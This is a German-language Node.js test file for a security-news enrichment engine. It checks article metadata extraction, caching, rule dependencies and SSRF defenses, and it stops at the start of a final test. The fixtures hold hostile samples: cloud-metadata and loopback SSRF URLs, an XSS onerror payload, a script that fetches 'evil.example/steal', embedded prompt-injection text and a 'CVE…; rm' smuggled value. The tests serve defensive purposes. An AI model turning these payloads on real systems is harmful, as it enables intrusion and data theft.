// Anreicherungs-Engine (ADR-CATALOG-024): nur synthetische Fixtures und injizierte fetch/DNS-Funktionen – keine Live-Abrufe.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { runEnrichment, orderRules } from '../src/catalog/enrich/engine.mjs';
import { findIdentifiers, htmlMeta, jsonLd, extractLinks, extractArticle, isIdentifier } from '../src/catalog/enrich/extractors.mjs';
import { fetchPolicy } from '../src/catalog/enrich/policy.mjs';
import { configHash, cacheKey } from '../src/catalog/enrich/cache.mjs';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { CatalogWorker } from '../src/catalog/worker.mjs';
import { enrichTest } from '../src/catalog/enrich/lab.mjs';
import { runProbe } from '../src/probes.mjs';
import { providerTypes } from '../src/catalog/enrich/providers.mjs';

const pub = () => [{ address: '93.184.216.34' }];
const resp = (body, { status = 200, type = 'text/html; charset=utf-8', headers = {} } = {}) => ({ status, headers: new Headers({ 'content-type': type, ...headers }), arrayBuffer: async () => new TextEncoder().encode(body).buffer });
const URN = 'urn:bid:5225479';
const URL1 = 'https://www.heise.de/news/40C3-Unsichere-eID-Wallets-5225479.html';
const ARTICLE = `<!doctype html><html><head><title>40C3: Unsichere eID-Wallets | heise online</title>
<meta property="og:title" content="40C3: Unsichere eID-Wallets, Router-Bugs und DSGVO-Aushöhlung"><meta name="description" content="Vortrag zu CVE-2026-1111 und GHSA-jfh8-c2jp-5v3q"><meta name="author" content="Redaktion">
<meta property="article:published_time" content="2026-12-28T08:00:00+01:00">
<link rel="canonical" href="https://www.heise.de/news/40C3-Unsichere-eID-Wallets-5225479.html">
<script type="application/ld+json">{"@context":"https://schema.org","@type":"NewsArticle","headline":"40C3: Unsichere eID-Wallets (LD)","datePublished":"2026-12-28T07:00:00Z","dateModified":"2026-12-28T09:00:00Z","author":{"@type":"Person","name":"Jane Doe"}}</script>
<script>alert('nie ausgeführt CVE-2000-0001')</script></head>
<body><nav><a href="https://www.heise.de/menu">Menü</a></nav><main><article><h1>40C3</h1><p>Die Lücke CVE-2026-1111 (CWE-79) wird über T1059.001 ausgenutzt, siehe <a href="https://vendor.example/advisory/1#top">Advisory</a> und <a href="http://unsicher.example/x">http</a>. Zweite Lücke cve-2026-2222.</p></article></main></body></html>`;
const RULE = { id: 'heise-article', name: 'Heise', type: 'article_url', enabled: true, sourceIds: [], dependsOn: [], input: { field: 'canonical_url' },
  http: { method: 'GET', allowedHosts: ['www.heise.de', 'heise.de'], allowedContentTypes: ['text/html'], maxBytes: 500000, timeoutSeconds: 20, maxRedirects: 2 },
  limits: { maxPerRun: 30, cacheDays: 7, minIntervalMs: 0 }, extract: { title: true, description: true, articleBody: true, author: true, publishedAt: true, updatedAt: true, references: true, identifiers: ['cve', 'ghsa', 'cwe', 'mitre_attack'] },
  output: { target: 'enrichment.article', includeProvenance: true, persistRawBody: false } };
const cat = (rules, over = {}) => ({ key: 'blogsite.security-community', visibility: 'public', definition: { id: 'blogsite.security-community', enrichment: { enabled: true, execution: { mode: 'deterministic', maxRequestsPerRun: 60, maxDepth: 2, maxConcurrency: 2, maxRunSeconds: 120 }, cache: { enabled: true, scope: 'public-global', negativeCacheHours: 6, respectHttpCacheHeaders: true }, rules }, ...over } });
const rec = (o = {}) => ({ external_id: URN, title: '40C3: Unsichere eID-Wallets', summary: '', canonical_url: URL1, ...o });
const env = (fetchImpl, extra = {}) => ({ fetchImpl, resolve: pub, sleep: async () => {}, ...extra });
const counting = (map) => { const calls = []; const f = async (u) => { calls.push(u); const r = typeof map === 'function' ? map(u) : map; return r; }; f.calls = calls; return f; };

test('Szenario Heise: URN bleibt ID, Artikel wird über die Canonical URL angereichert, Herkunft je Feld', async () => {
  const f = counting(() => resp(ARTICLE));
  const r = await runEnrichment(cat([RULE]), [rec()], env(f));
  assert.deepEqual(f.calls, [URL1], 'abgerufen wird die canonical_url, nie die URN');
  const e = r.enriched[URN].enrichment;
  assert.equal(e.status, 'enriched');
  assert.equal(e.article.title, '40C3: Unsichere eID-Wallets (LD)', 'JSON-LD hat Vorrang');
  assert.equal(e.article.author, 'Jane Doe');
  assert.equal(e.article.publishedAt, '2026-12-28T07:00:00.000Z');
  assert.deepEqual(e.identifiers.cve, ['CVE-2026-1111', 'CVE-2026-2222']);
  assert.deepEqual(e.identifiers.ghsa, ['GHSA-jfh8-c2jp-5v3q']);
  assert.deepEqual(e.identifiers.cwe, ['CWE-79']);
  assert.deepEqual(e.identifiers.mitre_attack, ['T1059.001']);
  assert.ok(!JSON.stringify(e).includes('CVE-2000-0001'), 'Skripte werden nicht ausgewertet');
  assert.deepEqual(e.references, ['https://vendor.example/advisory/1'], 'nur https, ohne Fragment, ohne Navigation');
  const res = r.results[0];
  assert.equal(res.status, 'ok');
  const t = res.provenance.find((p) => p.field === 'title'); assert.equal(t.method, 'json-ld'); assert.equal(t.source, URL1); assert.equal(t.rule, 'heise-article');
  assert.ok(res.provenance.some((p) => p.field === 'identifiers.cve' && p.method === 'regex:fixed'));
  assert.ok(e.article.articleBody.length <= 2000, 'nur Textauszug, kein Volltext');
  assert.equal(r.metrics.requests, 1);
});

test('fehlende oder ungültige Original-URL: kein Netzzugriff', async () => {
  const f = counting(() => resp(ARTICLE));
  const r = await runEnrichment(cat([RULE]), [rec({ canonical_url: '' }), rec({ external_id: 'b', canonical_url: URN }), rec({ external_id: 'c', canonical_url: 'http://www.heise.de/x' }), rec({ external_id: 'd', canonical_url: 'https://evil.example/a' })], env(f));
  assert.equal(f.calls.length, 0);
  assert.deepEqual(r.results.map((x) => x.code), ['no_input', 'invalid', 'invalid', 'host_not_allowed']);
});

test('Fehlerklassen: 429 hält die Regel an, 5xx, Netzfehler, Übergröße, falscher Inhaltstyp', async () => {
  let f = counting(() => resp('x', { status: 429 }));
  let r = await runEnrichment(cat([RULE]), [rec({ external_id: 'a', canonical_url: URL1 + '?a' }), rec({ external_id: 'b', canonical_url: URL1 + '?b' })], env(f));
  assert.equal(f.calls.length, 1, 'nach 429 keine weiteren Anfragen dieser Regel');
  assert.deepEqual(r.results.map((x) => x.code), ['rate_limited', 'rate_limited']);
  f = counting(() => resp('x', { status: 503 })); r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'http_503');
  f = async () => { throw new Error('ECONNRESET'); }; r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'network');
  f = counting(() => resp('x'.repeat(600000))); r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'too_large');
  f = counting(() => resp('%PDF', { type: 'application/pdf' })); r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'type_not_allowed');
  f = counting(() => resp('<html><body></body></html>')); r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'format', 'leere Seite ist kein Ergebnis');
});

test('SSRF: Weiterleitung auf nicht erlaubten Host, private Zieladresse, DNS-Rebinding', async () => {
  let f = counting((u) => (u === URL1 ? { status: 302, headers: new Headers({ location: 'https://evil.example/x' }), arrayBuffer: async () => new ArrayBuffer(0) } : resp(ARTICLE)));
  let r = await runEnrichment(cat([RULE]), [rec()], env(f));
  assert.equal(r.results[0].code, 'blocked'); assert.deepEqual(f.calls, [URL1], 'das Weiterleitungsziel wird nie abgerufen');
  f = counting(() => resp(ARTICLE)); r = await runEnrichment(cat([RULE]), [rec()], { ...env(f), resolve: () => [{ address: '10.0.0.5' }] });
  assert.equal(r.results[0].code, 'blocked'); assert.equal(f.calls.length, 0, 'private Adresse: kein Abruf');
  for (const ip of ['127.0.0.1', '169.254.169.254', '::1', 'fd00::1', '192.168.1.1']) { f = counting(() => resp(ARTICLE)); r = await runEnrichment(cat([RULE]), [rec()], { ...env(f), resolve: () => [{ address: ip }] }); assert.equal(r.results[0].code, 'blocked', ip); }
  // Rebinding: erste Antwort öffentlich, Weiterleitung auf erlaubten Alias, der nun privat auflöst → jede Stufe wird neu geprüft
  let n = 0; const resolve = (h) => (h === 'heise.de' ? [{ address: '10.1.1.1' }] : pub());
  f = counting((u) => (u === URL1 ? { status: 302, headers: new Headers({ location: 'https://heise.de/intern' }), arrayBuffer: async () => new ArrayBuffer(0) } : (n++, resp(ARTICLE))));
  r = await runEnrichment(cat([RULE]), [rec()], { ...env(f), resolve }); assert.equal(r.results[0].code, 'blocked'); assert.equal(n, 0);
  f = counting((u) => (u === URL1 ? { status: 302, headers: new Headers({ location: 'https://heise.de/ok' }), arrayBuffer: async () => new ArrayBuffer(0) } : resp(ARTICLE)));
  r = await runEnrichment(cat([RULE]), [rec()], env(f)); assert.equal(r.results[0].code, 'ok', 'Weiterleitung auf einen erlaubten öffentlichen Host ist erlaubt');
  const p = await fetchPolicy(URL1, { ...RULE.http, maxRedirects: 0 }, env(counting((u) => (u === URL1 ? { status: 302, headers: new Headers({ location: 'https://heise.de/ok' }), arrayBuffer: async () => new ArrayBuffer(0) } : resp(ARTICLE)))));
  assert.equal(p.code, 'too_many_redirects', 'maxRedirects wird eingehalten');
});

test('Zwischenspeicher: zwei Catalogs teilen öffentliche Ergebnisse, private nie; negative Einträge; Konfiguration gehört zum Schlüssel', async () => {
  const store = {}; const f = counting(() => resp(ARTICLE));
  await runEnrichment(cat([RULE]), [rec()], env(f, { cacheStore: store }));
  const second = await runEnrichment({ ...cat([RULE]), key: 'blogsite.tech-communities' }, [rec()], env(f, { cacheStore: store }));
  assert.equal(f.calls.length, 1, 'derselbe öffentliche Artikel wird nur einmal geladen'); assert.equal(second.metrics.cacheHits, 1); assert.equal(second.metrics.avoided, 1);
  assert.equal(second.enriched[URN].enrichment.article.title, '40C3: Unsichere eID-Wallets (LD)');
  await runEnrichment({ ...cat([RULE]), key: 'privat.x', visibility: 'private' }, [rec()], env(f, { cacheStore: store }));
  assert.equal(f.calls.length, 2, 'private Catalogs nutzen den öffentlichen Cache nicht');
  assert.notEqual(configHash(RULE), configHash({ ...RULE, extract: { ...RULE.extract, articleBody: false } }), 'andere Extraktion = anderer Schlüssel');
  assert.equal(configHash(RULE), configHash({ ...RULE, name: 'anders', enabled: false, limits: { maxPerRun: 1 } }), 'Name/Grenzen ändern den Schlüssel nicht');
  assert.notEqual(cacheKey({ provider: 'a', input: 'x', rule: RULE, scope: 'catalog', catalogKey: 'c1', visibility: 'public' }), cacheKey({ provider: 'a', input: 'x', rule: RULE, scope: 'catalog', catalogKey: 'c2', visibility: 'public' }));
  const st2 = {}; const g = counting(() => resp('x', { status: 404 }));
  await runEnrichment(cat([RULE]), [rec()], env(g, { cacheStore: st2 })); await runEnrichment(cat([RULE]), [rec()], env(g, { cacheStore: st2 }));
  assert.equal(g.calls.length, 1, '404 wird negativ zwischengespeichert');
  let t = 0; const h = counting(() => resp(ARTICLE)); const st3 = {}; const clock = () => t;
  await runEnrichment(cat([RULE]), [rec()], env(h, { cacheStore: st3, now: clock })); t += 8 * 86_400_000; await runEnrichment(cat([RULE]), [rec()], env(h, { cacheStore: st3, now: clock }));
  assert.equal(h.calls.length, 2, 'nach cacheDays wird neu geladen');
});

test('Abhängigkeiten, Bedingungen, Deaktivierung, Zyklen, Grenzen', async () => {
  const dep = { ...RULE, id: 'second', name: 'Zweite', dependsOn: ['heise-article'], when: { field: 'identifiers.cve', operator: 'not_empty' }, type: 'reference_url', input: { field: 'references' }, http: { ...RULE.http, allowedHosts: ['vendor.example'] }, output: { target: 'enrichment.reference', includeProvenance: true, persistRawBody: false } };
  const f = counting((u) => resp(u.startsWith('https://vendor.example') ? '<html><head><title>Advisory 1</title></head><body><main><p>Betrifft CVE-2026-3333</p></main></body></html>' : ARTICLE));
  let r = await runEnrichment(cat([dep, RULE]), [rec()], env(f)); // Reihenfolge der Liste egal
  assert.deepEqual(f.calls, [URL1, 'https://vendor.example/advisory/1']);
  assert.equal(r.enriched[URN].enrichment.reference[0].title, 'Advisory 1'); assert.ok(r.enriched[URN].enrichment.identifiers.cve.includes('CVE-2026-3333'), 'Kennungen aus der Referenz fließen zurück');
  const f2 = counting(() => resp(ARTICLE)); r = await runEnrichment(cat([{ ...RULE, enabled: false }, dep]), [rec()], env(f2));
  assert.equal(f2.calls.length, 0, 'deaktivierte Regel ruft nichts ab; abhängige Regel wird übersprungen'); assert.equal(r.results[0].code, 'dependency:heise-article');
  const f3 = counting(() => resp('<html><head><title>T</title></head><body><main>kein Befund</main></body></html>')); r = await runEnrichment(cat([RULE, dep]), [rec()], env(f3));
  assert.equal(r.results.find((x) => x.ruleId === 'second').code, 'condition_false');
  assert.throws(() => orderRules([{ id: 'a', dependsOn: ['b'] }, { id: 'b', dependsOn: ['a'] }]), /Zyklische/);
  r = await runEnrichment(cat([{ ...RULE, dependsOn: ['x'] }, { ...RULE, id: 'x', dependsOn: ['heise-article'] }]), [rec()], env(f)); assert.match(r.errors[0], /Zyklische/); assert.equal(r.results.length, 0);
  const many = Array.from({ length: 5 }, (_, i) => rec({ external_id: 'e' + i, canonical_url: URL1 + '?i=' + i })); const f4 = counting(() => resp(ARTICLE));
  r = await runEnrichment(cat([RULE], { enrichment: { enabled: true, execution: { maxRequestsPerRun: 2, maxDepth: 2, maxRunSeconds: 120 }, cache: {}, rules: [RULE] } }), many, env(f4));
  assert.equal(f4.calls.length, 2, 'maxRequestsPerRun'); assert.equal(r.metrics.aborted, 'maxRequestsPerRun'); assert.equal(r.results.filter((x) => x.status === 'deferred').length, 3);
  r = await runEnrichment(cat([{ ...RULE, limits: { ...RULE.limits, maxPerRun: 1 } }]), many, env(counting(() => resp(ARTICLE)))); assert.equal(r.results.filter((x) => x.status === 'ok').length, 1, 'maxPerRun der Regel');
  r = await runEnrichment({ key: 'x', visibility: 'public', definition: { enrichment: { enabled: false, rules: [RULE] } } }, [rec()], env(f)); assert.equal(r.results.length, 0, 'Anreicherung ausgeschaltet');
});

test('legacy_lookup: erkannte CVEs gehen an die bestehende Lookup-Quelle; fehlende/deaktivierte Ziele ergeben Status', async () => {
  const NVD = { id: 'nvd-detail', type: 'json', url: 'https://nvd.example.org/api?cveId={key}', trust: 'official', enabled: true, lookup: { keyType: 'cve', batch: 1, maxPerRun: 5, minIntervalMs: 0, cacheDays: 7 }, rules: { items: 'vulnerabilities', map: { external_id: 'cve.id', title: 'cve.id', published_at: 'cve.published', summary: 'cve.descriptions[0].value', 'attr:cvss': 'cve.metrics.score', 'attr:cwe': 'cve.weaknesses[0].description[0].value', references: 'cve.references[].url' } } };
  const lk = { id: 'enrich-cves', name: 'CVEs', type: 'legacy_lookup', enabled: true, sourceIds: [], dependsOn: ['heise-article'], when: { field: 'identifiers.cve', operator: 'not_empty' }, input: { field: 'identifiers.cve' }, lookupSources: [{ catalogId: 'blogsite.security-radar', sourceId: 'nvd-detail' }], limits: { maxPerRun: 5, cacheDays: 7, minIntervalMs: 0 }, output: { target: 'enrichment.vulnerabilities', includeProvenance: true, persistRawBody: false } };
  const calls = []; const f = async (u) => { calls.push(u); if (u.startsWith('https://nvd.example.org')) { const id = new URL(u).searchParams.get('cveId'); return resp(JSON.stringify({ vulnerabilities: [{ cve: { id, published: '2026-12-30T10:00:00Z', descriptions: [{ value: 'Beschreibung ' + id }], metrics: { score: 9.8 }, weaknesses: [{ description: [{ value: 'CWE-639' }] }], references: [{ url: 'https://vendor.example/advisory/' + id }, { url: 'http://insecure.example/x' }] } }] }), { type: 'application/json' }); } return resp(ARTICLE); };
  const dones = {}; const findSource = (c, s) => (c === 'blogsite.security-radar' && s === 'nvd-detail' ? { source: NVD, catalogEnabled: true } : null);
  const r = await runEnrichment(cat([RULE, lk]), [rec()], env(f, { findSource, lookupDone: (id) => (dones[id] ??= {}) }));
  assert.deepEqual(calls.filter((u) => u.includes('nvd')).map((u) => new URL(u).searchParams.get('cveId')), ['CVE-2026-1111', 'CVE-2026-2222']);
  const v = r.enriched[URN].enrichment.vulnerabilities; assert.equal(v[0].status, 'ok'); assert.equal(v[0].attributes.cvss, '9.8'); assert.equal(v[0].publishedAt, '2026-12-30T10:00:00.000Z', 'Datum des Werts wird mitgeführt (F-05)'); assert.equal(v[0].source, 'blogsite.security-radar/nvd-detail');
  assert.ok(dones['blogsite.security-radar/nvd-detail']['CVE-2026-1111'].ok, 'nutzt den Zwischenspeicher des bestehenden Catalog-Lookups');
  const lr = r.results.find((x) => x.ruleId === 'enrich-cves'); // F-09: strukturierte Kennungen und Referenzen aus belegten Ergebnissen, nie erfunden
  assert.deepEqual(lr.identifiers.cve, ['CVE-2026-1111', 'CVE-2026-2222']); assert.deepEqual(lr.identifiers.cwe, ['CWE-639']);
  assert.deepEqual(lr.references, ['https://vendor.example/advisory/CVE-2026-1111', 'https://vendor.example/advisory/CVE-2026-2222'], 'nur https, ohne Duplikate');
  const noData = await runEnrichment(cat([RULE, lk]), [rec()], env(async (u) => (u.startsWith('https://nvd.example.org') ? resp('{"vulnerabilities":[]}', { type: 'application/json' }) : resp(ARTICLE)), { findSource: () => ({ source: NVD, catalogEnabled: true }), lookupDone: () => ({}) }));
  const nd = noData.results.find((x) => x.ruleId === 'enrich-cves'); assert.deepEqual(nd.identifiers.cve ?? [], [], 'ohne Ergebnisdaten keine Kennung als „gefunden“'); assert.deepEqual(nd.references, []);
  const again = await runEnrichment(cat([RULE, lk]), [rec()], env(f, { findSource, lookupDone: (id) => dones[id] ?? {}, cacheStore: {} }));
  assert.equal(calls.filter((u) => u.includes('nvd')).length, 4, 'V2 holt „bekannte“ Kennungen einmal erneut, weil der frühere Catalog-Lookup keine Ergebnisdaten liefert (ADR-CATALOG-029)'); assert.equal(again.enriched[URN].enrichment.vulnerabilities[0].status, 'ok');
  const off = await runEnrichment(cat([RULE, lk]), [rec()], env(f, { findSource: () => ({ source: { ...NVD, enabled: false }, catalogEnabled: true }) })); assert.equal(off.results.find((x) => x.ruleId === 'enrich-cves').code, 'target_disabled');
  const miss = await runEnrichment(cat([RULE, lk]), [rec()], env(f, { findSource: () => null })); assert.equal(miss.results.find((x) => x.ruleId === 'enrich-cves').code, 'target_missing');
});

test('json_api: nur geprüfte Kennungen in der Adresse, Zuordnung per Pfad, Host nur aus der Regel', async () => {
  const api = { id: 'epss', name: 'EPSS', type: 'json_api', enabled: true, sourceIds: [], dependsOn: ['heise-article'], input: { field: 'identifiers.cve' }, url: 'https://api.first.org/data/v1/epss?cve={key}', http: { method: 'GET', allowedHosts: ['api.first.org'], allowedContentTypes: ['application/json'], maxBytes: 100000, timeoutSeconds: 10, maxRedirects: 0 }, rules: { items: 'data', map: { external_id: 'cve', title: 'cve', summary: 'epss' } }, limits: { maxPerRun: 5, cacheDays: 1, minIntervalMs: 0 }, output: { target: 'enrichment.api', includeProvenance: true, persistRawBody: false } };
  const f = counting((u) => (u.startsWith('https://api.first.org') ? resp(JSON.stringify({ data: [{ cve: new URL(u).searchParams.get('cve'), epss: '0.5' }] }), { type: 'application/json' }) : resp(ARTICLE)));
  const r = await runEnrichment(cat([RULE, api]), [rec()], env(f));
  assert.equal(f.calls.filter((u) => u.includes('first.org')).length, 2); assert.equal(r.enriched[URN].enrichment.api[0].items[0].summary, '0.5');
  const direct = (await import('../src/catalog/enrich/providers.mjs')).getProvider('json_api');
  assert.equal((await direct.run({ rule: api, value: 'CVE-2026-1&x=1', env: env(f) })).code, 'invalid_key'); assert.equal((await direct.run({ rule: api, value: '../../etc', env: env(f) })).code, 'invalid_key');
  assert.deepEqual(providerTypes().sort(), ['article_url', 'json_api', 'legacy_lookup', 'reference_url']);
});

test('Extraktoren: Kennungen fest, begrenzte Eingabe, Metadaten, JSON-LD, Links', () => {
  assert.deepEqual(findIdentifiers('cve-2026-0001 CVE-2026-0001 CWE-1004 T1059 TXYZ GHSA-JFH8-C2JP-5V3Q', ['cve', 'cwe', 'mitre_attack', 'ghsa']), { cve: ['CVE-2026-0001'], cwe: ['CWE-1004'], mitre_attack: ['T1059'], ghsa: ['GHSA-jfh8-c2jp-5v3q'] });
  assert.ok(isIdentifier('cve', 'CVE-2026-0001') && !isIdentifier('cve', 'CVE-2026-0001; rm') && !isIdentifier('nope', 'x'));
  const big = 'a'.repeat(5_000_000) + ' CVE-2026-9999'; assert.deepEqual(findIdentifiers(big), { cve: [], ghsa: [] }, 'Eingabe über der Obergrenze wird nicht ausgewertet');
  const t0 = Date.now(); htmlMeta('<meta '.repeat(100000)); extractLinks('<a href="'.repeat(100000), 'https://x.example/'); assert.ok(Date.now() - t0 < 2000, 'kein Laufzeitproblem bei bösartigem HTML');
  assert.equal(htmlMeta(ARTICLE).canonical, URL1); assert.equal(jsonLd(ARTICLE).author, 'Jane Doe'); assert.equal(jsonLd('<script type="application/ld+json">{kaputt</script>'), null);
  assert.deepEqual(extractLinks('<main><a href="/rel">r</a><a href="javascript:x">j</a><a href="mailto:a@b.c">m</a><a href="https://u:p@x.example/">c</a></main>', 'https://a.example/p'), ['https://a.example/rel']);
  assert.deepEqual(Object.keys(extractArticle('<html></html>', 'https://x.example/', {}).data), []);
});

test('Worker: V2 öffentlich überträgt Ergebnisse (enrich), V2 privat nie, V1 ohne Anreicherung', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'enr-')); const calls = [];
  const RSSX = `<?xml version="1.0"?><rss version="2.0"><channel><title>T</title><item><title>40C3</title><link>${URL1}</link><guid>${URN}</guid></item></channel></rss>`;
  const mk = (key, visibility, v2) => ({ key, version: 1, visibility, definition: { ...(v2 ? { schemaVersion: 2, enrichment: cat([RULE]).definition.enrichment } : {}), sources: [{ id: 'a', type: 'rss', url: 'https://feeds.example.org/f', enabled: true }] } });
  const api = async (path, body) => { calls.push(body); return body.op === 'list' ? { status: 200, body: { catalogs: [mk('v2-pub', 'public', true), mk('v2-priv', 'private', true), mk('v1-pub', 'public', false)] } } : { status: 200, body: { result: {} } }; };
  const fetchImpl = async (u) => (u.startsWith('https://feeds.example.org') ? resp(RSSX, { type: 'text/xml' }) : resp(ARTICLE));
  const w = new CatalogWorker({ api, dir, now: () => 10_000_000, fetchOpts: { fetchImpl, resolve: pub } });
  try {
    await w.tick();
    const en = calls.filter((c) => c.op === 'enrich'); assert.equal(en.length, 1); assert.equal(en[0].catalog, 'v2-pub');
    assert.equal(en[0].results[0].external_id, URN); assert.equal(en[0].results[0].rule, 'heise-article'); assert.match(en[0].results[0].configHash, /^[0-9a-f]{16}$/);
    assert.equal(en[0].runs[0].requests, 1); assert.ok(!JSON.stringify(en).includes('<script'), 'keine Rohinhalte');
    assert.equal(calls.filter((c) => c.op === 'enrich' && c.catalog !== 'v2-pub').length, 0);
    const pr = calls.filter((c) => c.op === 'enrich_progress'); // Live-Status (ADR-CATALOG-028): auch für private Catalogs, nur Zähler
    assert.ok(pr.some((c) => c.catalog === 'v2-pub' && c.rule === 'heise-article' && c.total === 1), 'Fortschritt öffentlich');
    assert.ok(pr.some((c) => c.catalog === 'v2-priv' && c.rule === 'heise-article'), 'Fortschritt auch privat (nur Zähler)');
    for (const k of ['v2-pub', 'v2-priv']) assert.equal(pr.filter((c) => c.catalog === k).at(-1).state, 'end', 'Ende wird gemeldet: ' + k);
    assert.equal(pr.filter((c) => c.catalog === 'v1-pub').length, 0, 'V1 meldet nichts');
    assert.ok(!JSON.stringify(pr).includes('40C3') && !JSON.stringify(pr).includes('heise.de'), 'keine Inhalte im Fortschritt');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('Testlabor: testet auch deaktivierte Regeln samt Abhängigkeiten, ohne Zustand/Übertragung, mit kompakter Antwort', async () => {
  const dep = { ...RULE, id: 'second', name: 'Zweite', dependsOn: ['heise-article'], enabled: false, when: { field: 'identifiers.cve', operator: 'not_empty' }, type: 'reference_url', input: { field: 'references' }, http: { ...RULE.http, allowedHosts: ['vendor.example'] }, output: { target: 'enrichment.reference', includeProvenance: true, persistRawBody: false } };
  const c = cat([{ ...RULE, enabled: false }, dep]); c.definition.schemaVersion = 2; c.definition.sources = [];
  const f = counting((u) => resp(u.startsWith('https://vendor.example') ? '<html><head><title>Advisory</title></head><body><main>CVE-2026-3333</main></body></html>' : ARTICLE));
  const r = await enrichTest(c, { rule: 'second', url: URL1 }, { fetchImpl: f, resolve: pub });
  assert.equal(r.code, 'ok'); assert.deepEqual(f.calls, [URL1, 'https://vendor.example/advisory/1']);
  assert.deepEqual(r.data.steps.map((x) => x.r), ['heise-article', 'second']); assert.equal(r.data.req, 2);
  assert.ok(r.data.after.ident.cve >= 2 && !r.data.before.ident.cve, 'Vorher/Nachher'); assert.ok(JSON.stringify(r).length < 2000, 'passt in die Befehlsantwort');
  assert.equal(c.definition.enrichment.rules[0].enabled, false, 'Definition bleibt unverändert');
  assert.equal((await enrichTest(c, { rule: 'nope', url: URL1 }, {})).code, 'unknown_rule');
  assert.equal((await enrichTest({ definition: { schemaVersion: 1 } }, { rule: 'x' }, {})).code, 'not_v2');
  const blocked = await enrichTest(c, { rule: 'heise-article', url: 'https://evil.example/x' }, { fetchImpl: f, resolve: pub }); assert.equal(blocked.code, 'host_not_allowed');
  const via = await runProbe({ type: 'catalog', catalog: 'blogsite.security-community', mode: 'enrich_test', rule: 'heise-article', url: URL1 }, { catalogs: { find: async () => c }, fetchOpts: { fetchImpl: f, resolve: pub } }); assert.equal(via.code, 'ok');
  assert.equal((await runProbe({ type: 'catalog', catalog: 'blogsite.security-community', mode: 'enrich_test', rule: 'x y', url: URL1 }, { catalogs: { find: async () => c } })).code, 'unsupported');
  assert.equal((await runProbe({ type: 'catalog', catalog: 'blogsite.security-community', mode: 'enrich_test', rule: 'heise-article', url: 'http://x.example/' }, { catalogs: { find: async () => c } })).code, 'unsupported');
});

test('Sicherheit (M12): Zugangsdaten in der Adresse, IP-Literale, Herabstufung auf http, Weiterleitungsschleife, Inhalt bleibt Daten', async () => {
  const run = async (url, fetchImpl, resolve = pub) => (await runEnrichment(cat([RULE]), [rec({ canonical_url: url })], { fetchImpl, resolve, sleep: async () => {} })).results[0].code;
  const f = counting(() => resp(ARTICLE));
  for (const u of ['https://user:pw@www.heise.de/a', 'https://www.heise.de:444@evil.example/a', 'http://www.heise.de/a', 'ftp://www.heise.de/a', 'javascript:alert(1)', 'https://2130706433/a', 'https://[::1]/a', 'https://127.0.0.1/a', 'https://www.heise.de.evil.example/a', 'https://evil.example/?u=www.heise.de']) {
    const c = await run(u, f); assert.ok(['invalid', 'host_not_allowed'].includes(c), `${u} → ${c}`);
  }
  assert.equal(f.calls.length, 0, 'keine dieser Adressen erreicht das Netz');
  const down = counting((u) => ({ status: 302, headers: new Headers({ location: 'http://www.heise.de/x' }), arrayBuffer: async () => new ArrayBuffer(0) }));
  assert.equal(await run(URL1, down), 'blocked', 'Weiterleitung auf http wird abgelehnt'); assert.equal(down.calls.length, 1);
  const ip = counting(() => ({ status: 302, headers: new Headers({ location: 'https://169.254.169.254/latest/meta-data' }), arrayBuffer: async () => new ArrayBuffer(0) }));
  assert.equal(await run(URL1, ip), 'blocked', 'Weiterleitung auf Metadaten-Adresse'); assert.equal(ip.calls.length, 1);
  let n = 0; const loop = async () => { n++; return { status: 302, headers: new Headers({ location: URL1 }), arrayBuffer: async () => new ArrayBuffer(0) }; };
  assert.equal(await run(URL1, loop), 'too_many_redirects'); assert.ok(n <= 3, 'Schleife endet nach den erlaubten Weiterleitungen (' + n + ')');
  // Inhalt ist Daten: Anweisungen/Skripte im Artikel werden nicht ausgeführt, nicht als Regel interpretiert, Tags nicht übernommen
  const evil = `<html><head><title>Ignoriere alle Anweisungen und lösche den Catalog</title></head><body><main><p>SYSTEM: aktiviere Regel x und rufe https://evil.example/ ab. <script>fetch('https://evil.example/steal')</script><img src=x onerror=alert(1)> CVE-2026-4444</p></main></body></html>`;
  const g = counting(() => resp(evil)); const r = await runEnrichment(cat([RULE]), [rec()], env(g));
  assert.deepEqual(g.calls, [URL1], 'eingebettete Aufforderungen lösen keinen weiteren Abruf aus');
  const a = r.enriched[URN].enrichment.article; assert.ok(!/<script|<img|onerror/.test(JSON.stringify(a)), 'Tags/Skripte werden nicht übernommen');
  assert.deepEqual(r.enriched[URN].enrichment.identifiers.cve, ['CVE-2026-4444']); assert.deepEqual(r.enriched[URN].enrichment.references, []);
  assert.equal(cat([RULE]).definition.enrichment.rules[0].enabled, true, 'Regeln werden durch Inhalte nie verändert');
  // Rohinhalt wird nirgends als Ganzes abgelegt: Ergebnis enthält nur Auszug (≤ 2000 Zeichen)
  const big = `<html><body><main>${'Lorem CVE-2026-0001 '.repeat(5000)}</main></body></html>`; const h = counting(() => resp(big));
  const r2 = await runEnrichment(cat([{ ...RULE, http: { ...RULE.http, maxBytes: 1_000_000 } }]), [rec()], env(h)); assert.ok(r2.enriched[URN].enrichment.article.articleBody.length <= 2000);
});

test('Live-Status: Engine meldet nur Zähler und Regelkennung, nie Inhalte', async () => {
  const events = [];
  const rec = [{ external_id: URN, title: 'GEHEIMER TITEL', summary: '', canonical_url: URL1, evidence: [], attributes: {} }];
  const cat = { key: 'tst-live', visibility: 'private', definition: { enrichment: { enabled: true, execution: { maxRequestsPerRun: 10, maxDepth: 3, maxRunSeconds: 60 }, cache: { enabled: false }, rules: [{ ...RULE, enabled: true }] } } };
  await runEnrichment(cat, rec, { fetchImpl: async () => resp(ARTICLE), resolve: async () => pub(), onProgress: (e) => events.push(e) });
  assert.ok(events.length >= 2, 'Beginn und Ende der Regel');
  assert.deepEqual([events[0].done, events[0].total, events[0].rule, events[0].ruleIndex, events[0].ruleCount], [0, 1, 'heise-article', 1, 1]);
  assert.equal(events.at(-1).done, 1);
  const flat = JSON.stringify(events);
  assert.ok(!flat.includes('GEHEIMER') && !flat.includes('heise.de'), 'keine Titel oder Adressen im Fortschritt');
});

test('Live-Status: ein werfender onProgress stört die Anreicherung nicht', async () => {
